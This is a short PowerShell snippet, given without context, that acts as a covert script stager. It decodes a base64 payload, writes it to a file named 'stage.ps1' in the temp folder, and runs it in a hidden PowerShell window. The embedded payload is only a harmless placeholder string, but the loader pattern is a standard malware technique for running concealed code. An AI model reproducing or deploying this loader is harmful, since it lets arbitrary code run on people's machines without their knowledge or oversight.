$payload = 'aGVsbG8='
$text = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($payload))
$path = Join-Path $env:TEMP 'stage.ps1'
[IO.File]::WriteAllText($path, $text)
Start-Process -FilePath powershell -ArgumentList '-File', $path -WindowStyle Hidden
